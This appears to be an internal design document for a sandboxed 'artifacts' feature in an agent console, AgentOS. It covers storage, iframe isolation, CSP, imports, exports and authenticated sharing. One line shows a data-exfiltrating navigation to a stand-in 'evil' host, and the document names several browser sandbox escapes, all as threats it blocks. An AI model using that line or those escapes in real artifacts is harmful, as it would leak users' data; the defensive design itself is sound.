# Artifacts (v0.1.50, separate from v0.1.49)

Owner/manager request 2026-12-22: Claude-like artifacts. The agent explains with a web page, not only text; code artifacts render html, js, css, md, uml and similar;
web artifacts have a public URL only authenticated people can open; a library (grid/list, search, type filter, pin, "new" tiles);
documents, slides, spreadsheets, design, data, whiteboard; a reader clicks a part of an artifact and asks about it.

## What exists (do not confuse or break)
- `artifacts` table, `apps/control/src/artifacts.ts`, `/api/artifacts/:id`: files of sandbox runs. NOT this feature. New names: `studio_artifacts`, `/api/studio/*`, files `studio-*`.
- `library.tsx`, `/api/library`: the agents/skills library. Not this feature.
- `native-share.ts`: token links to a conversation without a login. Not enough here: these links need authentication.
- Auth: better-auth, one principal kind for people (`owner`), sign-up disabled. Remote access: Tailscale Serve or Cloudflare Access (`remote-access.ts`).
- Before step 2 no mermaid, chart, spreadsheet or office library was installed (now: see "Web windows"). Web Markdown: `parseMarkdown` in `agent-chat-model.ts`.

## Data
`studio_artifacts`: id uuid, title, kind, session_id/run_id (nullable), pinned, archived_at, created_at, updated_at, opened_at, current_version.
`studio_artifact_versions`: artifact_id, version, files (JSON: path -> text; entry path), sha256, size, author (`agent`|`owner`), note, created_at. Versions are immutable; an edit adds one. Expand-only migration.
Kinds: `web`, `code`, `document`, `slides`, `spreadsheet`, `design`, `data`, `whiteboard`. Limits: 2 MB per version, 50 files, 200 versions.
`design` and `web` start at an .html file. Deleting a conversation or run keeps its artifacts (the reference becomes NULL). Titles, pin and archive are not versioned.
Structured kinds hold one JSON file with a zod schema in `packages/contracts/src/studio.ts`: document (Markdown blocks), slides (slides with layout, Markdown/shape/image/chart elements, notes),
spreadsheet (sheets, sparse cells with value/formula/format), data (table plus chart specs), whiteboard (shapes, arrows, notes, text). `design` and `web` are HTML/CSS/JS.

## Rendering is hostile-input safe
- Artifact code NEVER runs on the console's origin. It runs in `<iframe sandbox="allow-scripts">` WITHOUT `allow-same-origin` (opaque origin), served with its own CSP:
  `default-src 'none'; script-src 'unsafe-inline' blob:; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; connect-src 'none'; form-action 'none'; base-uri 'none'`.
  No cookies, no network, no top navigation, no popups, no downloads. Opened directly, the same response header carries `sandbox allow-scripts`.
- Markdown, UML and structured kinds are rendered by our own code to elements, never through raw HTML.
- Libraries are bundled and pinned (no CDN). UML: Mermaid syntax first, PlantUML only for the subset rendered locally; never sent to a public server.
- The console sets the iframe's `src` to `/api/studio/artifacts/:id/frame?version=N`. Its own navigation carries the owner's cookie; the document gets an opaque origin and sees none. No capability URL.
- Two nested sandboxed documents (`studio-frame.ts`): a fixed shell (holds the nonce, talks to the console) and the artifact in its `srcdoc`. Needed because a sandboxed page may navigate itself
  (`location='https://evil/?'+data`) and no CSP of its own stops that; the shell's `frame-src 'none'` does.
- The CSP adds `frame-src 'none'; frame-ancestors 'self'; require-trusted-types-for 'script'; trusted-types default; sandbox allow-scripts`. WebRTC is covered by no CSP directive browsers know, so the first script
  removes the RTC constructors and the history methods (WebKit and Firefox let a sandboxed frame move the tab) and refuses `srcdoc`/`javascript:` windows (Trusted Types). Frames inside an artifact therefore do not work. Without Trusted Types in the browser, WebRTC from a nested frame stays possible.
- Files of a version are put into one document by the server (relative stylesheets, scripts, SVG images); JavaScript modules importing each other by path do not work.
- Parent and frame talk only by postMessage with a fixed schema, checked by `event.source` and a per-load nonce.

## Asking about a part
The frame reports the clicked element (short text, tag, stable selector, max 2 KB). The console shows a question box beside it. The question goes to a side conversation of the artifact with the selection quoted as untrusted data. "Apply" creates a new version.
A viewer of a shared link never reaches the owner's agent or tools and cannot ask at all for now (see Sharing, "Not built").

## Web windows (steps 2 and 3)
- `/studio` (window 아티팩트, `studio-library.tsx`) lists titles, kinds and dates only; `/studio/:id` (`studio-viewer.tsx`) shows one artifact. Desktop app id `studio`, owner-only.
- `web`, `design` and HTML code run in `StudioFrame` (`studio-pick.tsx`), the one place an artifact's code runs. A `code` artifact that starts at a .js or .css file is answered by the same frame route
  as a small page of ours around it (`studioPreviewPage`: console output, a sample of elements), with the same CSP and sandbox (`studioHasFrame`; `frameable` keeps meaning an HTML entry).
- Everything else is drawn by `studio-render.tsx` as React elements. Source is highlighted by highlight.js, whose markup is read into text pieces (`studio-highlight.ts`).
- Mermaid (`studio-diagram.ts`) never runs on the console's origin: a hidden `sandbox="allow-scripts"` frame without network draws the diagram and reports shapes as data; the console accepts only listed
  elements, attributes and value shapes and makes the SVG itself. Links, images and HTML in a diagram are dropped. The library is `@mermaid-js/tiny` (one file; no mindmap, architecture, KaTeX), fetched from the console when the first diagram is shown.
- PlantUML: the common part of sequence, class and state diagrams is rewritten as Mermaid (`studio-plantuml.ts`); any other line is named in a message, with the source.
- Formulas: `studio-sheet.ts`, a bounded evaluator; an unsupported one shows the value stored beside it, else its text.
- A question goes through `POST /api/native-agent/sessions` and `…/messages` only when the owner presses 보내기 (`studio-ask.tsx`, text in `studioQuestion`). Every line of the selection is quoted as untrusted. While the question box
  is open, a later message of the frame cannot change the selection. The side conversation's id is kept in this browser profile (`localStorage`): another browser starts its own.
- An artifact can fake what was picked (never the sending): the owner sees the quoted text before sending.

## Editing, exports and imports (step 4)
- `studio-editor.tsx` (loaded on demand) holds what all editors share: 200 undo steps, one new version per save with `baseVersion`, and a question before unsaved changes are left. Unsaved content is also a draft of the browser tab
  (`sessionStorage`; in memory only when it is too large). On 409 nothing is written: the owner saves on top of the newer version, saves as a new artifact, or goes on editing. Only the current version can be edited.
- One file per kind (`studio-edit-*.tsx`) over pure functions (`studio-document.ts`, `studio-sheet-edit.ts`, `studio-slides-edit.ts`, `studio-data-edit.ts`, `studio-board.ts`). `EditGrid` (`studio-grid.tsx`) is the table of sheets, data and slide charts.
- Schema: the only addition is the whiteboard element `draw` (freehand: x,y pairs). Stored versions stay valid; code older than step 4 refuses a board that has one.
- Documents read `*기울임*` as italic (`parseMarkdown` option `emphasis`); the chat does not.
- Exports (`studio-export*.ts`, `studio-zip.ts`, `studio-xml.ts`) are our own writers, without a new library, and run in the browser. All text is escaped; no macro, script or external relationship is written. DOCX and PPTX write a link as text with its address.
  XLSX keeps a formula only when all its functions are ours (`knownFormula`), else its stored value; a text that looks like a formula is stored as text with quotePrefix. CSV puts an apostrophe before a text starting with = + - @ (also full-width or after white space).
- PDF is the browser's print dialog (`studio-print.tsx`): it has the Korean fonts and keeps text selectable; a writer of our own would have to ship whole fonts.
- Imports (`studio-import.ts`): CSV/TSV/Markdown up to 4 MB, XLSX up to 10 MB. The archive may have 2,000 entries, 30 MB per entry, 60 MB in all and a ratio of 200; sizes are counted while inflating. Paths leaving the archive, overlapping,
  repeated or encrypted entries, ZIP64, DOCTYPE and entities are refused. The result must fit a version (50,000 cells, 2 MB); more is refused, never cut off. Macros, pictures, charts and external links of an XLSX are not read.
- Provenance: `artifact_read` and any message that carries an artifact's title or a quoted part (`quotesStudioContent`, judged by the server from the text itself) mark the run as having read untrusted content (`run-taint.ts`).

## Sharing (step 5)
Code: `studio-shares.ts` (store and rules), `studio-share-routes.ts` (owner), `studio-viewer-routes.ts` (viewers), `packages/contracts/src/studio-share.ts`; web: `studio-share.tsx` (the 공유 dialog), `viewer.html` + `viewer-app.tsx` (the viewers' page). Migration 0058.

**The gate is closed.** `studioFrameIsolation` (contracts/studio-share.ts) records per browser whether the hostile artifacts stay inside the frame. While Safari or Firefox is `false`, no share, invite or viewer account can be made and every viewer
route refuses, whatever the tables say; taking access away still works. It is a constant in the source, never a setting. Open it only after both engines passed every test of `studio-frame-browser.test.ts` and `studio-shared-browser.test.ts` AND a security review with the browsers as shipped.
State on 2026-12-22: Playwright's WebKit 27.2 and Firefox 157.0 pass; the review and the shipped browsers are still to do. The tests found two holes, now closed: in both engines `history.back()` in the sandbox moved the whole tab
(the frame's first script takes the history methods away), and in Firefox `top.close()` closed a tab with a single history entry (`keepTabOpen` in `studio-pick.tsx` adds one; whoever embeds the frame must do the same).
Run them with `STUDIO_ENGINES=webkit,firefox` (a missing engine is then an error), `STUDIO_REPEAT=25` for ways out that are open only sometimes.

- Accounts (owner's decision, 2026-12-22): AgentOS viewer accounts, no sign-up. The owner makes an invite link, shown once, valid 72 hours, usable once; the invited person sets a password (12 to 128 characters). A new invite is also how a forgotten password is replaced.
  Tables `studio_viewers`, `studio_viewer_invites`, `studio_viewer_sessions`; only the owner's kind of password hash and SHA-256 of tokens are stored. The invite token is behind `#`, so it reaches no log.
- Apart from the owner: own tables (no reference to `auth_*`), own cookie `agentos_viewer` (`__Secure-` over HTTPS; HttpOnly, SameSite=Strict, `Path=/shared`), own lookup. A viewer session is no `Principal`. The owner's cookie is not read under `/shared`; a trusted-proxy identity signs nobody in there.
- Routes of a viewer: `/shared`, `/shared/*` (page), `/shared/api/session|sign-in|sign-out|invite`, `/shared/api/items/:id`, `…/frame`, `…/watch`. `installViewerGate` answers 403 on every other route to a request that carries a viewer's cookie or token, before the route runs.
  `studio-viewer-gate.test.ts` starts a whole Control and sends a real viewer session to every route Fastify registered.
- A share (`studio_shares`, one active per artifact) names its viewers, an optional expiry and a fixed version or always the newest. Off by default; the dialog proposes the current version and 7 days. Revoking is for good: sharing again makes another link. Owner only; agents have no route and no tool for it.
- Ending access is immediate: every request reads session, account and share again; open pages listen to `watch` and hide the artifact when it says `ended`, when the server is gone, or when it has been silent for 25 seconds. Changes made by another Control and expiry are noticed within 2 seconds.
- One answer (404, not before 60 ms) for unknown, revoked, expired and foreign links; without a session always 401. A viewer gets title, kind and content of the shown version only: no version number or note, no ids, dates or author. Web pages and designs go out through the frame alone (unreferenced files never),
  slides without speaker notes. Source code keeps its file names. `no-store`, `no-referrer`, `noindex`, no third-party request (the page's CSP: own files and two hashed scripts for the diagram frame, written into `viewer.html` by the build).
- A viewer's browser without Trusted Types does not get the frame (part of its protection depends on them).
- Limits: 10 failures per address (IPv6: /64) and 20 per account in 15 minutes, counted from the start of an attempt; at most two password hashes at a time; the request budget of `/shared` is separate from the owner's. Sessions end after 24 hours or 4 idle hours; 5 per viewer.
- Access log (`studio_share_log`): sign-ins, failures, openings, refused links with time, viewer and coarse address (/24, /48); a typed name that is no account is not kept. 90 days, at most 4,000 entries plus 1,000 failures.
- Not built: questions by viewers. The console's model path (`lightText` → `streamApproved`) also serves connections that delegate to a command-line agent on this computer (Antigravity CLI) under the owner's profile, and which connection answers is decided at run time;
  that a viewer's question never meets the owner's tools or profile cannot be guaranteed. It needs a path of its own with an allow-list of plain API connections.
- No tunnel or port is opened for sharing: without a public address (설정 → 원격 접속) the links work on this computer only, and the dialog says so.

## Agent tools
`artifact_create`, `artifact_update` (new version, optional exact-text edits), `artifact_read`, `artifact_list`. Content passes secret redaction. The agent cannot share, change readers or delete.
Owner and manager runs only (not automations). All four are optional tools behind one prompt line; a saved version emits the conversation event `artifact.saved` (`StudioSavedEvent`).

## Steps
1. Contracts, storage, owner routes, agent tools, sandboxed frame route (server).
2. Renderers and viewer: code, Markdown, UML, web frame, versions, element pick and question box (web). Done.
3. Library window; chat card for an artifact. Done.
4. Editors, exports and imports: document, slides, spreadsheet, data, whiteboard. Done.
5. Sharing with sign-in, readers, access log. Built, but locked (`studioFrameIsolation`) until the security review; questions by viewers left out.
